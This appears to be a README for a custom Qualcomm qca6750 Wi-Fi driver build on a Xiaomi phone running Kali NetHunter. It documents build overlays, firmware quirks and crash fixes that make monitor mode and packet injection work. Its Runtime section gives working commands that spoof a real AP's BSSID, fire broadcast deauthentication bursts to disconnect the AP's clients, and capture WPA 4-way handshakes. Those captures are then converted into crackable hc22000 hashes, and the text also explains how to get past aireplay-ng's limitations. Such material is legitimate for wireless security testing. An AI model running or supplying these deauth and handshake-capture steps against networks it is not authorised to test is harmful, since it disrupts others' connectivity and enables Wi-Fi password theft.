# 97C-aligned build (path C) — qca6750 monitor + injection

This folder is the **firmware-aligned** variant of the port. Instead of the
kaanapali qcacld base (`WLAN.LA.2.0.r3-11300-kaanapali.0` → host **5.2.1.152V**),
it builds the host from the **device's own vendor qcacld** so the host version
matches the on-device firmware and the WMI/HTT skew goes away.

- Source base: `peridot-dev/android_kernel_xiaomi_sm8635-modules @ lineage-23.2`,
  subtree `qcom/opensource/wlan` → host **5.2.1.97C** (same build `97` as the
  stock `97I` driver).
- Kernel stays the Theettam GKI (vermagic unchanged).
- Device: Xiaomi peridot (POCO F6 / Redmi Turbo 3), SM8635/cliffs, internal
  **qca6750 over icnss2/SNOC** (not PCIe), KernelSU + Kali NetHunter chroot.
- FW confirmed: build id `30067fff`, board `8 0 0 0 20`.

Aligning to 97C removed the 152V WMI/HTT skew and the `virtual_channel` cts2s
assert that plagued channel hopping; the injection C code compiled **unchanged**
(no WMI API signature edits were needed).

## Build

```sh
# 1. fetch the aligned source subtree (sparse, blobless)
./setup-97c-aligned.sh                 # clones into ~/qcacld3-97c-aligned/modules
# 2. point the build at it
source ./env.sh                        # WLAN_ROOT -> the 97C tree, WLAN_PROFILE=cliffs_monitor
# 3. apply the overlays (from the repo root) onto the 97C qcacld-3.0:
Q=~/qcacld3-97c-aligned/modules/qcom/opensource/wlan/qcacld-3.0
../apply-inject.sh        "$Q"         # base inject overlay (hdd + wma files)
../apply-mon-xmit.sh      "$Q"         # monitor .ndo_start_xmit -> inject enqueue
./fix-inject-kbuild.sh    "$Q"         # register inject objs via add-wlan-objs BEFORE module assembly
./apply-setmonch-97c.sh   "$Q"         # set_mon_ch carrier-on (FW never sends monitor vdev-up)
./apply-inject-srcmac-diag.sh "$Q"     # inj_src probe param + wire the FW tx-completion handler
./apply-inject-srcmac-fix.sh  "$Q"     # make inj_src writable (module_param_cb, not _string)
./apply-inject-pin-helper-97c.sh "$Q"  # pin helper vdev (never destroy on channel change)
./apply-inject-serialize-97c.sh  "$Q"  # pause inject during a monitor retune (RX-stall fix)
./apply-inject-prestop-wire-97c.sh "$Q"# destroy helper vdev before unload (clean teardown)
./apply-inject-moninit-97c.sh    "$Q"  # init injection on EVERY monitor-open (enables injection on the runtime con_mode path — see MONITOR-NOZYGOTE.md)
# 4. build (build-qca6750-monitor.sh also needs, vs 152V):
#      - an empty qcom/opensource/dataipa/config/dataipa_vendor.h stub (IPA off, force-included)
#      - CONFIG_QCA_WIFI_FTM_NL80211 := n in the generated defconfig
#        (Theettam GKI lacks CONFIG_NL80211_TESTMODE -> wlan_cfg80211_ftm redefinition)
#    WLAN_CTRL_NAME="wlan" and FEATURE_CNSS_HW_SECURE_DISABLE are already native
#    in 97C's pineapple_gki_qca6750 defconfig (no manual edit).
```

## Runtime

Load once per boot, then switch monitor ↔ STA with **no rmmod and no zygote** via
the runtime `con_mode` switch (full write-up: **`MONITOR-NOZYGOTE.md`**):

```sh
./wifi-custom-load.sh       # once per boot: load the custom driver as STA
                            # (full cfg80211+mac80211+qca swap + ONE zygote)
./mon 6                     # enter monitor+injection on ch6 — no rmmod, no zygote
# injection source MAC (addr2+addr3 of the inj_fire broadcast deauth):
echo -n d0:21:f9:d8:6b:48 > /sys/module/qca_cld3_qca6750/parameters/inj_src
echo 1 > /sys/module/qca_cld3_qca6750/parameters/inj_fire   # fire broadcast deauth
./mon-off                   # back to normal STA wifi, reconnects — no rmmod, NO zygote
```

`mon` requires the custom driver already loaded (`wifi-custom-load.sh`) and the
`apply-inject-moninit-97c.sh` overlay in the build (so injection initializes on
the con_mode monitor-open path). The custom `cfg80211.ko` is required for the
load — the stock one fails probe `-5` (see `MONITOR-NOZYGOTE.md`).

Handshake capture (all on the internal chip, no external adapter):

```sh
echo -n <AP_BSSID> > /sys/module/qca_cld3_qca6750/parameters/inj_src
timeout 40 tcpdump -i wlan0 -w /tmp/hs.pcapng -nn &
sleep 2; echo 1 > .../inj_fire; echo 1 > .../inj_fire   # short deauth burst (NOT continuous)
sleep 10; echo 1 > .../inj_fire                          # kick again; let clients reconnect
wait
hcxpcapngtool -o /tmp/hs.hc22000 /tmp/hs.pcapng
```

Confirmed end-to-end: monitor RX + spoofed-BSSID broadcast deauth injection +
4-way-handshake capture → valid `WPA*02` hashes, verified over the air by a
second monitor device. The whole monitor↔STA cycle keeps a single `phy#` alive,
so wifi reconnects with no zygote restart.

## The fixes and why

| Script | Problem | Fix |
|---|---|---|
| `apply-setmonch-97c.sh` | qca6750 FW never sends the monitor vdev-up event, so `iw set channel` times out `-110` | force `netif_carrier_on` + treat the timeout as success |
| `apply-inject-srcmac-fix.sh` | `module_param_string` exposes `inj_src` read-only on this kernel | switch to `module_param_cb` with `.set`/`.get` (writable, like `inj_fire`) |
| `apply-inject-srcmac-diag.sh` | `wma_handle_injection_fw_response` was dead code (its `integration.c` caller was dropped) → no FW tx status, nbuf leak, `desc_id out of bounds` spam | route injection desc_ids (`0x2000..0x2FFF`) to the handler in `wma_process_mgmt_tx_completion`; also adds the `inj_src` probe param |
| `apply-inject-pin-helper-97c.sh` | `ensure_tx_vdev` destroyed+recreated the helper STA vdev on every channel change; destroying a vdev while the monitor is live asserts the FW (`dispatch_wlan_pdev_cmds`) → SoC reset | **pin** the helper: create once, never destroy on channel change; TX channel rides `mgmt_params.chanfreq` per frame |
| `apply-inject-serialize-97c.sh` | injecting *while the monitor is mid-retune* races in FW → reboot (the real RX-stall / heavy-session reboot cause) | `set_mon_ch` marks a timestamp; the inject path skips frames for a 250 ms settle window so TX never overlaps a retune |
| `apply-inject-prestop-wire-97c.sh` | on unload, an orphaned helper vdev makes the FW assert in `dispatch_wlan_pdev_cmds` | wire `wma_injection_pre_stop_cleanup()` into `hdd_driver_unload` — destroy the helper (PEER_DELETE→VDEV_STOP→VDEV_DELETE) while WMI is alive, before the SoC remove |

## Firmware mgmt-TX behaviour (qca6750 / 30067fff), learned by A/B on-air tests

- **Source-MAC spoofing is allowed.** A broadcast deauth with `addr2`/`addr3`
  set to a real AP BSSID is transmitted unchanged — the FW does not overwrite
  the source. Broadcast deauth to kick an AP's clients works.
- **Unicast mgmt TX needs a FW peer.** A directed deauth (`addr1` = a specific
  client, i.e. `aireplay-ng -c <client>`) is dropped by the FW because that
  destination has no peer on the helper vdev. This — not the source MAC — is why
  `aireplay-ng -c ...` never reaches the air; omit `-c` (broadcast) and it works.
- **The tx-completion `status` is NOT a reliable "went on air" signal** for this
  self-injected path: frames confirmed on the air by a second device still come
  back as `DISCARDED(1)`. The second-device capture is ground truth.
- `aireplay-ng` broadcast also fails for an unrelated reason: it refuses to TX
  until it hears the target beacon, and it reads channel `-1` through this
  full-MAC driver. Use the driver's own `inj_src`+`inj_fire` broadcast instead.

## RX stall / reboot under heavy use — root cause

Pure channel hopping (120x) is fine; pure injection (400x) is fine. The stall /
reboot only appears when **injection is interleaved with channel changes**
(exactly what hcxdumptool / wifite do): the helper-vdev churn and the
inject-during-retune race. `pin-helper` + `serialize` together eliminate it —
the inject+hop stress that previously rebooted the device now runs with uptime
continuous.

## Background: the old rmmod mon-off (superseded by the `con_mode` switch)

Before the `con_mode` switch, mon-off reloaded the module and had to restart
`zygote`. That path is gone; the findings that drove it, still true:

1. WPSS remoteproc **recovery is disabled** by default
   (`/sys/class/remoteproc/remoteproc0` = `9bb00000.remoteproc-wpss`), so a
   subsystem dip escalates to a device crash. `echo enabled > .../recovery`
   makes it recover instead. (The scripts still set this, harmlessly.)
2. A **bare `rmmod` and leave** reboots a few seconds later — not a kernel panic
   (pstore empty) but the **Android wifi stack thrashing on a vanished driver**.
3. After an rmmod that destroys the cfg80211 wiphy, **wificond (compiled into
   system_server on this ROM) holds a stale netlink/wiphy binding** and every
   scan fails `-1` until system_server is restarted. This — *not* an "empty
   channel list"; the new wiphy actually re-advertises every channel, and a
   fresh `iw scan` works — is why the old mon-off needed `setprop ctl.restart
   zygote`. The `con_mode` switch never tears the wiphy down, so it needs no
   zygote. Full analysis: **`MONITOR-NOZYGOTE.md`**.

Still-useful diagnostics in this folder: `reload.sh` (hot-reload a freshly built
**monitor** `.ko` with no kernel reboot) and `rmmodcap.sh` (stream `/dev/kmsg` +
`logcat` with frequent `sync` to catch the delayed reboot trigger).
